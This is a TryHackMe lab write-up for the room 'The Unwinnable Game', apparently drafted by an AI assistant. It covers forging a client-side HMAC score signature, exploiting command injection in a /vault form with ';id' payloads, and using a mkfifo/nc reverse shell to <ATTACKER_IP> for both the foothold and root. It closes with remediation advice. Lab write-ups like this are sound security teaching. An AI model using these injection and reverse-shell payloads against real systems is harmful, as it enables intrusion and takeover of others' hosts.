---
layout: page
title: "TryHackMe: The Unwinnable Game — Writeup"
page_class: walkthrough
permalink: /aoc-sidequest-2026/
---

**Room:** [The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)  
**Difficulty:** Medium  
**Date completed:** 2026-12-07  
**Category:** Web application security

## Overview

A browser-based "whack-a-mole" style game that claims to be unwinnable. The win condition is enforced via a client-side HMAC signature that's verified server-side — but the signing key ships in the client JavaScript, making it forgeable. Beating the game unlocks a hidden `/vault` page, which exposes a "household recovery" form vulnerable to OS command injection, leading to a shell and privilege escalation via a maintenance script.

---

## Recon

**Tools used:** Nmap

```bash
nmap -sV -sC -O -T4 -n -Pn -oA fastscan <TARGET_IP>
```

**Findings:**
- Port `1337` open, running **Werkzeug httpd 3.1.9 (Python 3.12.3)** — a Flask development server.
- Browsing the web app revealed a `/static/` folder containing JavaScript files implementing a game and a hand-rolled SHA-256/HMAC library.

---

## Enumeration

**Tools used:** Burp Suite (Proxy, Repeater, Intruder), browser DevTools

While playing the game and intercepting traffic, score submissions looked like:

```json
{"score": 2, "sig": "b2b03d376a86a1bcd8bdc46a910878b14d8b885ff36e8d45092ab70a067d0575"}
```

Reviewing the two JS files in `/static/` showed exactly how `sig` is generated: `hmacSha256Hex(SCORE_SECRET, String(score))`, using a key (`SCORE_SECRET`) hardcoded directly in the client-side bundle.

Since the key is public, I generated valid signatures for arbitrary score values myself using the game's own hashing function in a browser console:

```js
for (x = 0; x <= 100; x++) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(x));
  console.log(x, sig);
}
```

**Findings:**
- The server appears to only grant a win above a certain score threshold.
- A hidden endpoint/page is referenced in the JS, intended to be visited only after winning.

---

## Vulnerability 1: Client-Side Secret Exposure (Forgeable HMAC Signature)

**CWE-321** — Use of Hard-coded Cryptographic Key.

**Where found:** `SCORE_SECRET` constant in the client-side JS under `/static/`.

**Steps:**
1. Extracted `SCORE_SECRET` and the `hmacSha256Hex` function directly from the page source.
2. Generated signatures for scores `0`–`100` using Burp Intruder, with the payload position on the `score` field and the matching `sig` computed per request via the script above.
3. Found that scores **above 49** were accepted as valid wins by the server.

**Result:**

```
Set-Cookie: session=eyJ3b24iOnRydWV9.axcFhg.W7No8NY1s1lRFOTAvX11-5waQL0
{"message":"That's... not supposed to happen.","ok":true,"won":true}
```

Decoding the first segment of the cookie (base64) confirmed the payload:

```json
{"won": true}
```

Since the signature only needed to be *valid*, not earned through actual gameplay, this bypassed the game's win condition entirely.

---

## Gaining Access: /vault

Using the `won:true` session cookie, I accessed the hidden `/vault` page referenced in the JS. It exposed a "household recovery" form:

```js
body: "household=" + encodeURIComponent(household)
```

posting to `/api/recover`.

---

## Vulnerability 2: OS Command Injection (CWE-78)

**Endpoint:** `/api/recover`

**Tools used:** Burp Repeater

**Payloads tried:**

```
household=test              # baseline
household=test;id            # command separator
household=test;whoami
```

**Result:**

```
[recover] searching the Cypher Stream for 'test'...
[recover] no bundle for 'test' in the stream.
[recover] check the household name and try again.
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

The `household` parameter was concatenated unsanitized into a server-side shell command. The `;` separator terminated the intended command and executed `id` independently, confirming arbitrary command execution as the `relay` user.

---

## Gaining a Foothold

**Payload used:**

```
household=test;rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER_IP> <PORT> >/tmp/f
```

**Listener:**

```bash
nc -lvnp <PORT>
```

**User obtained:** `relay`

Enumerating the home directory turned up a text file containing the first flag.

---

## Privilege Escalation

**Tools used:** LinPEAS (uploaded to `/tmp`), manual history review

**Findings:**
- `.bash_history` for the `relay` user contained commands from a previous session, pointing to a maintenance directory with a shell script and a `README`.
- Following the README's instructions, I ran the same reverse-shell technique against that script (on a different port), which executed with higher privileges.

**Command/payload used:**

```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER_IP> <PORT> > /tmp/f
```

(triggered via the maintenance script per the README instructions)

**User obtained:** `root`

Another text file in the resulting shell's accessible path contained the final flag.

---

## Flags

**User flag:**
```
THM{REDACTED}
```

**Root flag:**
```
THM{REDACTED}
```

---

## Lessons Learned / Remediation

- **Never trust client-side signing.** Any cryptographic secret shipped to the browser (HMAC keys, API keys) is effectively public. Signature generation and verification for anything security-relevant must happen entirely server-side, with the key never leaving the server.
- **Never build shell commands via string concatenation with user input.** Use APIs that execute a binary with an argument array and no shell interpretation (e.g. Python's `subprocess.run([...], shell=False)`), and strictly allow-list expected input rather than blocklisting dangerous characters.
- **Audit shell history and leftover scripts on production/lab hosts.** Sensitive operational details (paths, intended usage of maintenance scripts) leaking through `.bash_history` gave away the privilege-escalation path here.

A few things to double check before you push it:

Fill in the actual flag values only if TryHackMe's current writeup policy for this room allows it — otherwise keep them redacted as shown.
The session cookie/sig values shown are already expired/room-specific, but if you want to be extra cautious, you can redact those too.
If your GitHub Pages site needs Jekyll front matter (layout, date, categories), say so and I'll wrap this content in it — this version is plain markdown so it renders fine as a standalone file too.
